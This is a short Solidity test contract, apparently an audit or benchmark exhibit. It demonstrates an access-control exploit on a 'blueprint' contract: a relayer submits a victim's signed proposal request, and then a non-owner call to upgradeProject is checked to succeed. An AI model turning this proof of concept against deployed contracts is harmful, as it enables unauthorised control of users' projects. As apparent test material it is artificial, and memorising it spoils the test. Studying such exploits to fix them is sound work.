// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address relayer = address(0xBEEF);
        bytes32 pid = keccak256("victim-project-L05");
        string memory rec = "base64RecParam";
        string memory url = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        assertTrue(
            blueprint.getLatestProposalRequestID(victim) != bytes32(0),
            "victim project not created"
        );

        bool ok = _bypass(
            "nonOwnerUpgradeProject",
            address(blueprint),
            abi.encodeCall(blueprint.upgradeProject, (pid))
        );
        assertTrue(ok, "upgradeProject bypass failed");
    }
}
